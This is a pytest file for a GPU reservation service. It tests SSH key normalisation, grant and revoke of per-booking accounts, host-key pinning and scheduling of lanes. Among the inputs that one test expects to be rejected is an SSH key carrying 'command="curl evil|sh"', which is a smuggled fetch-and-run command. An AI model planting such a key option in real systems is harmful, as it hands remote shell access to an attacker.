"""Resident GPU reservation lanes, lifecycle, and SSH booking keys."""

import asyncio
import base64
import hashlib
import json
import re
import shlex
from contextlib import asynccontextmanager
from datetime import UTC, datetime, timedelta
from types import SimpleNamespace
from unittest.mock import AsyncMock, Mock
from uuid import uuid4

import asyncssh
import pytest
import pytest_asyncio
import yaml
from fastapi import HTTPException
from openstack.exceptions import ResourceNotFound
from pydantic import ValidationError
from sqlalchemy import Integer, MetaData
from sqlalchemy.ext.asyncio import async_sessionmaker, create_async_engine

from app.models.activity import ActivityLog
from app.models.db import (
    GpuBookingAccessWindow,
    GpuBookingQuota,
    GpuReservation,
    GpuReservationDomainSettings,
    GpuResidentInstance,
    GpuResidentManagementKey,
    GpuUserSshKey,
)
from app.models.gpu_package_request import GpuPackageRepositoryAnalysis, GpuPackageRequest, GpuResidentPackageInventory
from app.models.gpu_reservations import (
    AddGpuSshKeyRequest,
    CreateResidentReservationRequest,
    GpuReservationMode,
    GpuResidentInstanceRequest,
    ResidentAccessKey,
    UpdateResidentPowerRequest,
    UpdateResidentReservationRequest,
    floor_to_step,
    normalize_ssh_public_key,
)
from app.models.gpu_resident_package import GpuResidentPackageOperation
from app.models.gpu_resident_resize import GpuResidentResize
from app.models.gpu_resident_volume import GpuResidentVolume, GpuResidentVolumeLoan, GpuVolumeLoanAccess
from app.models.gpu_shared_volume import GpuSharedVolume, GpuSharedVolumeMember, GpuSharedVolumeNode
from app.models.gpu_vpn import GpuResidentVpn, GpuVpnGateway, GpuVpnProfile
from app.services import domain_scope, gpu_access, gpu_keys, gpu_resident, gpu_resident_power, gpu_resident_ssh
from app.services import gpu_reservations as base

DOMAIN = "domain-1"
PROJECT = "project-1"
USER = "user-1"
NOW = datetime.now(UTC)
ED25519 = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPublicKeyMaterialForTestsOnly000000000000"
RSA = "ssh-rsa " + "A" * 740
TOKEN = {
    "project_id": PROJECT,
    "domain_id": DOMAIN,
    "user_id": USER,
    "username": "alice.kim",
    "is_domain_manager": True,
}


def _naive(value: datetime) -> datetime:
    return value.astimezone(UTC).replace(tzinfo=None)


@pytest_asyncio.fixture
async def store(tmp_path, monkeypatch):
    engine = create_async_engine(f"sqlite+aiosqlite:///{tmp_path / 'gpu.sqlite'}")
    async with engine.begin() as conn:
        audit = ActivityLog.__table__.to_metadata(MetaData())
        if engine.dialect.name == "sqlite":
            audit.c.id.type = Integer()
        await conn.run_sync(audit.create)
        for model in (
            GpuBookingAccessWindow,
            GpuBookingQuota,
            GpuReservation,
            GpuResidentInstance,
            GpuResidentVolume,
            GpuResidentVolumeLoan,
            GpuVolumeLoanAccess,
            GpuSharedVolumeNode,
            GpuSharedVolume,
            GpuSharedVolumeMember,
            GpuResidentResize,
            GpuResidentPackageOperation,
            GpuResidentPackageInventory,
            GpuPackageRepositoryAnalysis,
            GpuPackageRequest,
            GpuResidentVpn,
            GpuVpnGateway,
            GpuVpnProfile,
            GpuReservationDomainSettings,
            GpuResidentManagementKey,
            GpuUserSshKey,
        ):
            await conn.run_sync(model.__table__.create)
    factory = async_sessionmaker(engine, expire_on_commit=False)
    monkeypatch.setattr(base, "get_session_factory", lambda: factory)
    monkeypatch.setattr(base, "is_db_available", lambda: True)
    monkeypatch.setattr(base, "_lock_profiles", AsyncMock())
    monkeypatch.setattr(base, "_verify_project_writer", AsyncMock(return_value={"roles": ["member"]}))
    monkeypatch.setattr(base, "_verify_project_domain", AsyncMock())
    monkeypatch.setattr(gpu_resident_ssh.k3s_crypto, "_get_key", lambda: bytes(32))
    # The manager proof is Keystone's (tests/test_principal_domain_manager.py); these tests choose its answer.
    monkeypatch.setattr(
        domain_scope,
        "principal_is_domain_manager",
        AsyncMock(side_effect=lambda principal, **_: principal["is_domain_manager"]),
    )

    async def passthrough(fn, *args, **kwargs):
        return fn(*args, **kwargs)

    monkeypatch.setattr(gpu_resident, "run_native", passthrough)
    yield factory
    await engine.dispose()


async def _seed_mode(factory, mode="resident"):
    async with factory() as session:
        session.add(GpuReservationDomainSettings(domain_id=DOMAIN, mode=mode))
        await session.commit()


async def _seed_resident(
    factory,
    *,
    name="lane-a",
    status="ready",
    instance_id="srv-a",
    floating_ip="203.0.113.7",
    fixed_ip=None,
    trust_id="trust-a",
    domain_id=DOMAIN,
    management="managed",
    ssh_host_key=None,
    gpu_count=1,
):
    resident = GpuResidentInstance(
        resident_id=str(uuid4()),
        domain_id=domain_id,
        project_id=PROJECT,
        created_by=USER,
        name=name,
        gpu_profile="h100",
        resource_class="CUSTOM_PCI_10DE_2330",
        gpu_count=gpu_count,
        profile_fingerprint="a" * 64,
        instance_request={"flavor_id": "flavor-1", "name": name},
        status=status,
        instance_id=instance_id,
        floating_ip=floating_ip,
        fixed_ip=fixed_ip,
        management=management,
        ssh_user=gpu_resident_ssh.management_account(domain_id),
        ssh_host_key=ssh_host_key,
        trust_id=trust_id,
    )
    async with factory() as session:
        session.add(resident)
        await session.commit()
    return resident


async def test_resident_settings_only_expose_instance_specs_to_managers(store):
    old = await _seed_resident(store, name="previous")
    current = await _seed_resident(store, name="current")
    spec = {"image_id": "image-1", "network_id": "network-1", "boot_volume_size_gb": 256}
    async with store() as session:
        row = await session.get(GpuResidentInstance, current.resident_id)
        row.instance_request = {**row.instance_request, **spec}
        await session.commit()

    settings = await gpu_resident.get_settings({**TOKEN, "is_domain_manager": True})
    managed = {row["resident_id"]: row for row in settings["resident_instances"]}
    assert {key: managed[current.resident_id][key] for key in spec} == spec
    assert {key: managed[old.resident_id][key] for key in spec} == dict.fromkeys(spec)
    assert settings["management_account"] == gpu_resident_ssh.management_account(DOMAIN)
    assert settings["management_public_key"].startswith("ssh-ed25519 ")
    assert managed[current.resident_id]["management"] == "managed"

    settings = await gpu_resident.get_settings({**TOKEN, "is_domain_manager": False})
    assert {row["resident_id"] for row in settings["resident_instances"]} == {old.resident_id, current.resident_id}
    assert all(spec.keys().isdisjoint(row) for row in settings["resident_instances"])
    assert {"management_account", "management_public_key"}.isdisjoint(settings)


def _request(resident_id, *, start, hours=2, key=ED25519, indices=None):
    return CreateResidentReservationRequest.model_validate(
        {
            "resident_id": resident_id,
            "starts_at": start.isoformat(),
            "ends_at": (start + timedelta(hours=hours)).isoformat(),
            "ssh_public_key": key,
            "gpu_indices": indices,
        }
    )


async def _reservation_row(factory, resident, *, status, start, end, released=False, **extra):
    row = GpuReservation(
        reservation_id=str(uuid4()),
        domain_id=resident.domain_id,
        project_id=PROJECT,
        user_id=USER,
        gpu_profile="h100",
        resource_class="CUSTOM_PCI_10DE_2330",
        profile_fingerprint="a" * 64,
        gpu_count=1,
        starts_at=_naive(start),
        ends_at=_naive(end),
        status=status,
        instance_request={"resident_id": resident.resident_id},
        revision="b" * 32,
        mode="resident",
        gpu_indices=None,
        resource_released_at=_naive(end) if released else None,
        resident_id=resident.resident_id,
        access_user="alice_kim_1a2b3c4d",
        ssh_public_key=ED25519,
        floating_ip=resident.floating_ip,
        **extra,
    )
    async with factory() as session:
        session.add(row)
        await session.commit()
    return row


class FakeCompute:
    def __init__(self):
        self.calls = []

    def set_server_metadata(self, server_id, **metadata):
        self.calls.append(("set", server_id, metadata))

    def delete_server_metadata(self, server_id, keys):
        self.calls.append(("delete", server_id, list(keys)))


@pytest.fixture
def vm(monkeypatch):
    """One reachable VM; tests describe its server record through ``vm.server``."""
    compute = FakeCompute()
    state = SimpleNamespace(compute=compute, server=None, started=[], opened=0)
    state.ports = Mock(
        return_value=[
            SimpleNamespace(
                fixed_ips=[{"ip_address": "2001:db8::a"}, {"ip_address": "10.0.0.7"}, {"ip_address": "10.0.0.8"}]
            ),
            SimpleNamespace(fixed_ips=[{"ip_address": "10.0.0.9"}]),
        ]
    )

    @asynccontextmanager
    async def connection(row):
        if not row.trust_id:
            raise gpu_resident.ResidentDelegationMissing
        state.opened += 1
        yield SimpleNamespace(
            compute=compute, network=SimpleNamespace(ports=state.ports), _afterglow_project_id=row.project_id
        )

    monkeypatch.setattr(gpu_resident, "_resident_connection", connection)
    monkeypatch.setattr(gpu_resident.nova, "get_server", lambda conn, server_id: state.server)
    monkeypatch.setattr(gpu_resident.nova, "start_server", lambda conn, server_id: state.started.append(server_id))
    state.host_key = asyncssh.generate_private_key("ssh-ed25519")
    state.ssh_commands = []
    state.ssh_auth = []
    state.reject_command = False
    state.reject_actions = set()
    state.exit_status = {}
    state.guest_output = {
        "revoke": b'end {"clean":true,"found":[],"cleared":[],"remaining":[],"remaining_count":0,"issues":[]}\n'
    }

    async def run(command, *, input, **kwargs):
        state.ssh_commands.append((command, input))
        if state.reject_command or _access(command)[0] in state.reject_actions:
            raise OSError("guest command failed")
        return SimpleNamespace(exit_status=state.exit_status.get(_access(command)[0], 0) if "bash" in command else 0)

    async def capture(connection, command, stdin, limit):
        assert limit > 0
        action, *args = _access(command)
        result = await connection.run(command, input=stdin)
        default = f"account {args[0]}\n".encode() if action == "resolve" else b""
        return result.exit_status, state.guest_output.get(action, default)

    monkeypatch.setattr(gpu_resident_ssh, "_capture", capture)

    @asynccontextmanager
    async def connect(host, *, username, client_keys, client_factory, **kwargs):
        policy = client_factory()
        if not policy.validate_host_public_key(host, host, 22, state.host_key):
            raise asyncssh.HostKeyNotVerifiable("untrusted host key")
        state.ssh_auth.append((host, username, client_keys[0].export_public_key().decode().strip()))
        yield SimpleNamespace(run=run)

    monkeypatch.setattr(gpu_resident_ssh.asyncssh, "connect", connect)
    return state


def _access(command):
    """The arguments of the account script in one SSH command."""
    return shlex.split(command)[6:] or [""]


def _access_calls(vm, action):
    return [args for command, _ in vm.ssh_commands if (args := _access(command))[0] == action]


def _server(resident, *, status="ACTIVE", metadata=None):
    return SimpleNamespace(
        project_id=PROJECT,
        status=status,
        metadata={"afterglow_gpu_resident_id": resident.resident_id, **(metadata or {})},
    )


# --- identity and key handling ------------------------------------------------


def test_linux_username_keeps_valid_names_and_never_collides_after_rewrites():
    assert gpu_access.linux_username("jung-geun", "u-1") == "jung-geun"
    rewritten = gpu_access.linux_username("Jung.Geun@lab.example", "u-1")
    other = gpu_access.linux_username("jung_geun_lab_example", "u-2")
    assert re.fullmatch(r"[a-z_][a-z0-9_-]{0,31}", rewritten)
    assert rewritten != gpu_access.linux_username("Jung.Geun@lab.example", "u-2")
    assert re.fullmatch(r"[a-z_][a-z0-9_-]{0,31}", other)
    for reserved in ("root", "ubuntu", "systemd-network", "afterglow"):
        assert gpu_access.linux_username(reserved, "u-1") != reserved
    assert re.fullmatch(r"[a-z_][a-z0-9_-]{0,31}", gpu_access.linux_username("1234", "u-1"))
    assert re.fullmatch(r"[a-z_][a-z0-9_-]{0,31}", gpu_access.linux_username(None, "u-1"))


def test_public_key_normalization_drops_options_and_comments_and_rejects_injection():
    assert normalize_ssh_public_key(ED25519 + " laptop comment") == ED25519
    for hostile in (
        'command="curl evil|sh" ' + ED25519,
        ED25519 + "\nssh-rsa " + "A" * 40,
        "ssh-dss AAAA" + "A" * 40,
        "not a key",
        "",
    ):
        with pytest.raises(ValueError):
            normalize_ssh_public_key(hostile)


def test_resident_request_needs_exactly_one_key_source_and_bounded_window():
    start = datetime(2030, 1, 1, tzinfo=UTC)
    base_body = {
        "resident_id": str(uuid4()),
        "starts_at": start.isoformat(),
        "ends_at": (start + timedelta(hours=1)).isoformat(),
    }
    with pytest.raises(ValidationError):
        CreateResidentReservationRequest.model_validate(base_body)
    with pytest.raises(ValidationError):
        CreateResidentReservationRequest.model_validate({**base_body, "key_name": "k", "ssh_public_key": ED25519})
    with pytest.raises(ValidationError):
        CreateResidentReservationRequest.model_validate(
            {**base_body, "key_name": "k", "ends_at": (start + timedelta(hours=49)).isoformat()}
        )


def test_on_demand_userdata_quotes_values_and_matches_requested_account():
    document = yaml.safe_load(gpu_access.on_demand_userdata("alice", public_key=ED25519, github_username=None))
    entry = document["users"][1]
    assert document["users"][0] == "default"
    assert entry["name"] == "alice" and entry["ssh_authorized_keys"] == [ED25519]
    github = yaml.safe_load(gpu_access.on_demand_userdata("alice", public_key=None, github_username="octocat"))
    assert github["users"][1]["ssh_import_id"] == ["gh:octocat"]
    with pytest.raises(HTTPException):
        gpu_access.on_demand_userdata("alice", public_key=None, github_username=None)


def test_resident_management_userdata_keys_only_the_dedicated_account():
    account = gpu_resident_ssh.management_account(DOMAIN)
    document = yaml.safe_load(gpu_access.resident_management_userdata(account, ED25519))
    assert document["users"] == [
        "default",
        {
            "name": account,
            "gecos": "Afterglow GPU reservation",
            "shell": "/bin/bash",
            "lock_passwd": True,
            "sudo": "ALL=(ALL) NOPASSWD:ALL",
            "ssh_authorized_keys": [ED25519],
        },
    ]
    assert set(document) == {"users", "runcmd"}
    assert document["runcmd"][0][-1] == account


@pytest.mark.parametrize(
    "fields",
    [
        {"management": "linked"},
        {"management": "linked", "instance_id": "srv", "network_id": None},
        {"management": "linked", "instance_id": "srv", "image_id": "image"},
        {"management": "linked", "instance_id": "srv", "ssh_user": "bad user"},
        {"management": "managed", "flavor_id": "flavor"},
        {"management": "managed", "flavor_id": "flavor", "image_id": "image", "instance_id": "srv"},
    ],
)
def test_resident_management_mode_rejects_incompatible_parameters(fields):
    with pytest.raises(ValidationError):
        GpuResidentInstanceRequest(name="Lane", **fields)


async def _pin_vm(lane, vm):
    vm.server = _server(lane)
    await gpu_resident_ssh.ensure_management_key(lane.domain_id)
    await gpu_resident._maintain_resident(lane, NOW)
    return await gpu_resident._read_resident(lane.resident_id)


async def test_management_key_and_account_are_domain_isolated(store, vm):
    public_a = await gpu_resident_ssh.ensure_management_key(DOMAIN)
    domain_b = "domain-2"
    public_b = await gpu_resident_ssh.ensure_management_key(domain_b)
    assert public_a != public_b
    assert await gpu_resident_ssh.ensure_management_key(DOMAIN) == public_a
    lane = await _seed_resident(store, domain_id=domain_b, status="starting")
    lane = await _pin_vm(lane, vm)
    assert lane.status == "ready"
    assert gpu_resident_ssh.management_account(DOMAIN) == "agm_06d968ff9f"
    assert gpu_resident_ssh.management_account(DOMAIN) != lane.ssh_user
    booking = await _reservation_row(store, lane, status="scheduled", start=NOW, end=NOW + timedelta(hours=1))
    await gpu_resident._grant(booking, NOW)
    await gpu_resident._revoke(await base._read_reservation(booking.reservation_id), NOW + timedelta(hours=1))
    assert (
        vm.ssh_auth == [(lane.floating_ip, lane.ssh_user, public_b)] * 6
    )  # probe, sync, CPU observation, resolve, grant, revoke
    async with store() as session:
        key_b = await session.get(GpuResidentManagementKey, domain_b)
        assert "PRIVATE KEY" not in key_b.encrypted_private_key


async def test_management_script_refuses_the_actual_linked_admin_login(store, vm):
    lane = await _pin_vm(await _seed_resident(store), vm)
    lane.ssh_user = "custom_admin"
    vm.ssh_commands.clear()
    with pytest.raises(gpu_resident_ssh.ManagementSshError):
        await gpu_resident_ssh.grant(lane, lane.floating_ip, str(uuid4()), lane.ssh_user, ED25519, NOW)
    with pytest.raises(gpu_resident_ssh.ManagementSshError):
        await gpu_resident_ssh.revoke(lane, lane.floating_ip, str(uuid4()), gpu_resident_ssh.management_account(DOMAIN))
    assert not vm.ssh_commands


async def test_readiness_requires_sudo_and_host_key_stays_pinned(store, vm):
    lane = await _seed_resident(store, status="starting")
    vm.reject_command = True
    lane = await _pin_vm(lane, vm)
    assert (lane.status, lane.last_error_code, lane.ssh_host_key) == ("starting", gpu_resident_ssh.UNAVAILABLE, None)
    assert vm.ssh_commands == [("sudo -n true", "")]
    vm.reject_command = False
    lane = await _pin_vm(lane, vm)
    assert lane.status == "ready"
    pinned = lane.ssh_host_key
    vm.host_key = asyncssh.generate_private_key("ssh-ed25519")
    vm.ssh_auth.clear()
    vm.ssh_commands.clear()
    await gpu_resident._maintain_resident(lane, NOW)
    changed = await gpu_resident._read_resident(lane.resident_id)
    assert (changed.status, changed.last_error_code, changed.ssh_host_key) == (
        "starting",
        gpu_resident_ssh.HOST_KEY_MISMATCH,
        pinned,
    )
    assert not vm.ssh_auth and not vm.ssh_commands


# --- service behaviour --------------------------------------------------------


async def test_mode_switch_is_blocked_while_the_other_mode_has_open_work(store):
    assert (await gpu_resident.get_settings(TOKEN))["mode"] == "on_demand"
    await gpu_resident.set_mode(TOKEN, GpuReservationMode.RESIDENT)
    resident = await _seed_resident(store)
    start = floor_to_step(datetime.now(UTC)) + timedelta(hours=1)
    held = await _reservation_row(store, resident, status="scheduled", start=start, end=start + timedelta(hours=1))
    with pytest.raises(HTTPException) as open_work:
        await gpu_resident.set_mode(TOKEN, GpuReservationMode.ON_DEMAND)
    assert open_work.value.detail == "gpu_reservation_mode_has_open_reservations"
    async with store() as session:
        stored = await session.get(GpuReservation, held.reservation_id)
        stored.status = "cancelled"
        await session.commit()
    with pytest.raises(HTTPException) as keeps_vm:
        await gpu_resident.set_mode(TOKEN, GpuReservationMode.ON_DEMAND)
    assert keeps_vm.value.detail == "gpu_reservation_mode_has_resident_instances"
    async with store() as session:
        await session.delete(await session.get(GpuResidentInstance, resident.resident_id))
        await session.commit()
    assert (await gpu_resident.set_mode(TOKEN, GpuReservationMode.ON_DEMAND))["mode"] == "on_demand"


async def test_each_resident_vm_is_an_exclusive_lane_and_users_get_distinct_accounts(store):
    await _seed_mode(store)
    lane_a = await _seed_resident(store, name="lane-a", fixed_ip="10.0.0.7")
    lane_b = await _seed_resident(store, name="lane-b")
    start = floor_to_step(datetime.now(UTC)) + timedelta(hours=1)
    first = await gpu_resident.create_resident_reservation(object(), TOKEN, _request(lane_a.resident_id, start=start))
    assert first["mode"] == "resident" and first["status"] == "scheduled"
    assert (first["access"]["user"], first["access"]["command"]) == (None, None)
    assert (first["access"]["host"], first["access"]["internal_ip"]) == ("203.0.113.7", "10.0.0.7")

    with pytest.raises(HTTPException) as taken:
        await gpu_resident.create_resident_reservation(
            object(), {**TOKEN, "user_id": "user-2"}, _request(lane_a.resident_id, start=start + timedelta(hours=1))
        )
    assert taken.value.detail == "gpu_resident_window_taken"
    await gpu_resident.create_resident_reservation(
        object(), TOKEN, _request(lane_a.resident_id, start=start + timedelta(hours=2))
    )  # adjacent windows share a boundary, not a minute
    other_lane = await gpu_resident.create_resident_reservation(
        object(), {**TOKEN, "user_id": "user-2"}, _request(lane_b.resident_id, start=start)
    )
    assert other_lane["resident_id"] == lane_b.resident_id


async def test_resident_reservations_require_resident_mode_and_existing_lane(store):
    start = floor_to_step(datetime.now(UTC)) + timedelta(hours=1)
    lane = await _seed_resident(store)
    with pytest.raises(HTTPException) as wrong_mode:
        await gpu_resident.create_resident_reservation(object(), TOKEN, _request(lane.resident_id, start=start))
    assert wrong_mode.value.detail == "gpu_reservation_mode_on_demand"
    await _seed_mode(store)
    with pytest.raises(HTTPException) as unknown:
        await gpu_resident.create_resident_reservation(object(), TOKEN, _request(str(uuid4()), start=start))
    assert unknown.value.status_code == 404


async def test_grant_pushes_only_the_booking_key_and_correct_user(store, vm):
    lane = await _pin_vm(await _seed_resident(store, fixed_ip="10.0.0.7"), vm)
    now = datetime.now(UTC)
    row = await _reservation_row(
        store, lane, status="scheduled", start=now - timedelta(minutes=1), end=now + timedelta(hours=2)
    )
    await gpu_resident._grant(row, now)
    command, key = vm.ssh_commands[-1]
    argv = shlex.split(command)
    assert argv[:4] == ["sudo", "-n", "/bin/bash", "-c"]
    assert argv[5:] == [
        "bash",
        "grant",
        row.access_user,
        row.reservation_id,
        row.ends_at.strftime("%Y%m%d%H%M%SZ"),
        "",
        "off",
        "off",
    ]
    assert key == f"{ED25519}\n" and ED25519 not in command
    assert not vm.compute.calls
    stored = await base._read_reservation(row.reservation_id)
    assert (stored.status, stored.instance_id, stored.floating_ip) == ("active", "srv-a", "203.0.113.7")
    assert base._access_dto(stored)["internal_ip"] == "10.0.0.7"


async def test_grant_waits_for_a_ready_vm_without_touching_it(store, vm):
    lane = await _seed_resident(store, status="starting")
    now = datetime.now(UTC)
    row = await _reservation_row(
        store, lane, status="scheduled", start=now - timedelta(minutes=1), end=now + timedelta(hours=1)
    )
    await gpu_resident._grant(row, now)
    stored = await base._read_reservation(row.reservation_id)
    assert (stored.status, stored.last_error_code) == ("waiting_capacity", "gpu_resident_not_ready")
    assert vm.opened == 0 and vm.compute.calls == []
    vm.server = _server(lane, status="BUILD")
    async with store() as session:
        (await session.get(GpuResidentInstance, lane.resident_id)).status = "ready"
        await session.commit()
    await gpu_resident._grant(stored, now)
    assert vm.compute.calls == []
    assert (await base._read_reservation(row.reservation_id)).status == "waiting_capacity"


async def test_grant_refuses_a_server_that_is_not_the_registered_resident(store, vm):
    lane = await _seed_resident(store)
    vm.server = SimpleNamespace(project_id=PROJECT, status="ACTIVE", metadata={"afterglow_gpu_resident_id": "other"})
    now = datetime.now(UTC)
    row = await _reservation_row(
        store, lane, status="scheduled", start=now - timedelta(minutes=1), end=now + timedelta(hours=1)
    )
    await gpu_resident._grant(row, now)
    assert vm.compute.calls == []
    async with store() as session:
        assert (await session.get(GpuResidentInstance, lane.resident_id)).last_error_code == (
            "gpu_resident_instance_identity_unverified"
        )


async def test_revoke_addresses_only_the_recorded_reservation_and_user(store, vm):
    lane = await _pin_vm(await _seed_resident(store), vm)
    now = datetime.now(UTC)
    ended = await _reservation_row(
        store,
        lane,
        status="active",
        start=now - timedelta(hours=2),
        end=now - timedelta(minutes=1),
        instance_id="srv-a",
    )
    vm.ssh_commands.clear()
    await gpu_resident._revoke(ended, now)
    assert vm.compute.calls == []
    stored = await base._read_reservation(ended.reservation_id)
    assert stored.status == "completed" and stored.resource_released_at is not None
    assert stored.session_end_report["clean"] is True

    [(command, key)] = vm.ssh_commands
    assert shlex.split(command)[5:] == ["bash", "revoke", ended.access_user, ended.reservation_id, "all"]
    assert not key


async def test_session_end_missing_and_unclean_reports_fence_overlap_and_hide_details(store, vm):
    lane = await _pin_vm(await _seed_resident(store), vm)
    now = datetime.now(UTC)
    ended = await _reservation_row(
        store, lane, status="active", start=now - timedelta(days=10), end=now - timedelta(days=8), instance_id="srv-a"
    )
    next_booking = await _reservation_row(store, lane, status="scheduled", start=now, end=now + timedelta(hours=1))
    good = vm.guest_output.pop("revoke")
    await gpu_resident._revoke(ended, now)
    row = await base._read_reservation(ended.reservation_id)
    assert row.resource_released_at is None and row.session_end_report is None
    assert not await gpu_resident._claim_grant(next_booking, lane, now)
    vm.exit_status = {"revoke": 75}
    vm.guest_output["revoke"] = (
        b'end {"clean":false,"found":[],"cleared":[],"remaining":[{"name":"sleep","pid":42}],'
        b'"remaining_count":1,"issues":["booked_gpu_busy"]}\n'
    )
    await gpu_resident._revoke(row, now)
    row = await base._read_reservation(ended.reservation_id)
    assert row.session_end_report["remaining"] == [{"name": "sleep", "pid": 42}]
    args = dict(starts_at=now - timedelta(days=1), ends_at=now + timedelta(days=1), resident_id=lane.resident_id)
    with pytest.raises(HTTPException) as error:
        await base.list_reservations(
            None, {**TOKEN, "is_domain_manager": False}, include_session_end_reports=True, **args
        )
    assert error.value.status_code == 403
    result = await base.list_reservations(
        None, {**TOKEN, "is_domain_manager": True}, include_session_end_reports=True, **args
    )
    assert result["items"][0]["session_end_report"] == row.session_end_report
    owner = base._dto(row, project_id=PROJECT, domain_id=DOMAIN, user_id=USER)
    assert owner["session_end_status"] == "checking" and "session_end_report" not in owner
    vm.exit_status = {}
    vm.guest_output["revoke"] = good
    await gpu_resident._revoke(row, now)
    row = await base._read_reservation(ended.reservation_id)
    assert base._dto(row, project_id=PROJECT, domain_id=DOMAIN, user_id=USER)["session_end_status"] == "ended"
    assert await gpu_resident._claim_grant(await base._read_reservation(next_booking.reservation_id), lane, now)


@pytest.mark.parametrize(
    ("status", "code", "resident_status"),
    [
        (64, "gpu_resident_ssh_config_unsupported", "starting"),
        (66, "gpu_resident_ssh_config_invalid", "starting"),
        (75, "gpu_resident_processes_remain", "ready"),
        (1, gpu_resident_ssh.UNAVAILABLE, "starting"),
    ],
)
async def test_an_incomplete_withdrawal_is_reported_and_retried(store, vm, status, code, resident_status):
    await _seed_mode(store)
    lane = await _pin_vm(await _seed_resident(store), vm)
    now = datetime.now(UTC)
    ended = await _reservation_row(
        store, lane, status="active", start=now - timedelta(hours=2), end=now, instance_id="srv-a"
    )
    vm.exit_status = {"revoke": status}
    await gpu_resident._revoke(ended, now)
    stored = await base._read_reservation(ended.reservation_id)
    assert (stored.status, stored.last_error_code, stored.resource_released_at) == ("completed", code, None)
    # Remaining processes of one account do not make the instance unavailable to the others.
    assert (await gpu_resident._read_resident(lane.resident_id)).status == resident_status
    vm.exit_status = {}
    await gpu_resident.access_tick(now=now + timedelta(seconds=30))
    assert (await base._read_reservation(ended.reservation_id)).resource_released_at is not None


async def test_an_active_booking_of_an_earlier_release_is_granted_again(store, vm):
    lane = await _pin_vm(await _seed_resident(store, gpu_count=2), vm)
    now = datetime.now(UTC)
    window = {"start": now - timedelta(hours=1), "end": now + timedelta(hours=1)}
    row = await _reservation_row(store, lane, status="active", instance_id="srv-a", **window)
    await _reservation_row(store, lane, status="completed", instance_id="srv-a", released=True, **window)
    await _reservation_row(store, lane, status="scheduled", **window)
    vm.ssh_commands.clear()
    await gpu_resident._maintain_resident(lane, now)
    entry = f"active:{row.access_user}:{row.reservation_id}:off:all:off"
    assert [_access(command) for command, _ in vm.ssh_commands[1:]] == [["sync", entry]]
    vm.ssh_commands.clear()
    vm.exit_status = {"sync": 65}
    await gpu_resident._maintain_resident(lane, now)
    expires = row.ends_at.strftime("%Y%m%d%H%M%SZ")
    assert [_access(command) for command, _ in vm.ssh_commands[1:]] == [
        ["sync", entry],
        ["grant", row.access_user, row.reservation_id, expires, "", "off", "off"],
    ]
    assert vm.ssh_commands[-1][1] == f"{ED25519}\n"
    assert (await base._read_reservation(row.reservation_id)).status == "active"
    assert (await gpu_resident._read_resident(lane.resident_id)).status == "ready"


@pytest.mark.parametrize(
    ("status", "code"),
    [(70, gpu_resident_ssh.GPU_UUID_UNAVAILABLE), (69, gpu_resident_ssh.GPU_MIG_UNSUPPORTED)],
)
async def test_a_gpu_selection_failure_concerns_only_its_booking(store, vm, status, code):
    lane = await _pin_vm(await _seed_resident(store, gpu_count=2), vm)
    now = datetime.now(UTC)
    window = {"start": now - timedelta(hours=1), "end": now + timedelta(hours=1)}
    row = await _reservation_row(store, lane, status="active", instance_id="srv-a", **window)
    async with store() as session:
        (await session.get(GpuReservation, row.reservation_id)).gpu_indices = [1]
        await session.commit()
    vm.ssh_commands.clear()
    vm.exit_status = {"sync": 65, "grant": status}
    await gpu_resident._maintain_resident(lane, now)
    assert _access_calls(vm, "sync") == [["sync", f"active:{row.access_user}:{row.reservation_id}:off:1:off"]]
    current = await base._read_reservation(row.reservation_id)
    assert (current.status, current.last_error_code) == ("active", code)
    assert (await gpu_resident._read_resident(lane.resident_id)).status == "ready"
    vm.exit_status = {"sync": 65}
    await gpu_resident._maintain_resident(lane, now)
    assert (await base._read_reservation(row.reservation_id)).last_error_code is None

    # The driver answers again and the installed selection is right: the check alone clears the code.
    vm.exit_status = {"sync": 65, "grant": status}
    await gpu_resident._maintain_resident(lane, now)
    assert (await base._read_reservation(row.reservation_id)).last_error_code == code
    vm.exit_status = {}
    vm.ssh_commands.clear()
    vm.guest_output["sync"] = f"limit {row.access_user} {row.reservation_id} not_enforced disabled -\n".encode()
    await gpu_resident._maintain_resident(lane, now)
    assert not _access_calls(vm, "grant")
    assert (await base._read_reservation(row.reservation_id)).last_error_code is None


@pytest.mark.parametrize(
    ("status", "expected"),
    [
        (64, ("starting", "gpu_resident_ssh_config_unsupported")),
        (66, ("starting", "gpu_resident_ssh_config_invalid")),
        (75, ("ready", None)),
    ],
)
async def test_an_instance_is_ready_only_when_its_accounts_are_secured(store, vm, status, expected):
    vm.exit_status = {"sync": status}
    lane = await _pin_vm(await _seed_resident(store, status="starting"), vm)
    assert (lane.status, lane.last_error_code) == expected


async def test_ambiguous_ssh_grant_is_revoked_before_a_successor_uses_the_lane(store, vm):
    await _seed_mode(store)
    lane = await _pin_vm(await _seed_resident(store), vm)
    start = NOW.replace(microsecond=0)
    next_start = start + timedelta(minutes=30)
    first = await _reservation_row(store, lane, status="scheduled", start=start, end=next_start)
    successor = await _reservation_row(
        store, lane, status="scheduled", start=next_start, end=next_start + timedelta(hours=1)
    )
    vm.reject_actions = {"grant", "revoke"}
    await gpu_resident._grant(first, NOW)
    claimed = await base._read_reservation(first.reservation_id)
    assert (claimed.status, claimed.instance_id) == ("waiting_capacity", lane.instance_id)
    await gpu_resident.access_tick(now=next_start)
    pending = await base._read_reservation(first.reservation_id)
    assert (pending.status, pending.resource_released_at) == ("completed", None)
    assert (await base._read_reservation(successor.reservation_id)).status == "waiting_capacity"
    vm.reject_actions.clear()
    await gpu_resident.resident_tick(now=next_start)
    vm.ssh_commands.clear()
    await gpu_resident.access_tick(now=next_start + timedelta(seconds=1))
    assert [_access(cmd)[0] for cmd, _ in vm.ssh_commands] == ["revoke", "resolve", "grant"]
    assert (await base._read_reservation(first.reservation_id)).resource_released_at is not None
    assert (await base._read_reservation(successor.reservation_id)).status == "active"


async def test_tick_withdraws_finished_access_before_issuing_the_next_on_one_vm(store, monkeypatch):
    await _seed_mode(store)
    lane = await _seed_resident(store)
    now = datetime.now(UTC).replace(microsecond=0)
    ended = await _reservation_row(
        store, lane, status="active", start=now - timedelta(hours=2), end=now, instance_id="srv-a"
    )
    waiting = await _reservation_row(store, lane, status="scheduled", start=now, end=now + timedelta(hours=1))
    order = []
    monkeypatch.setattr(gpu_resident, "_advance_resident", AsyncMock())
    monkeypatch.setattr(gpu_resident, "_revoke", AsyncMock(side_effect=lambda row, _: order.append(("revoke", row))))
    monkeypatch.setattr(gpu_resident, "_grant", AsyncMock(side_effect=lambda row, _: order.append(("grant", row))))
    await gpu_resident.access_tick(now=now)
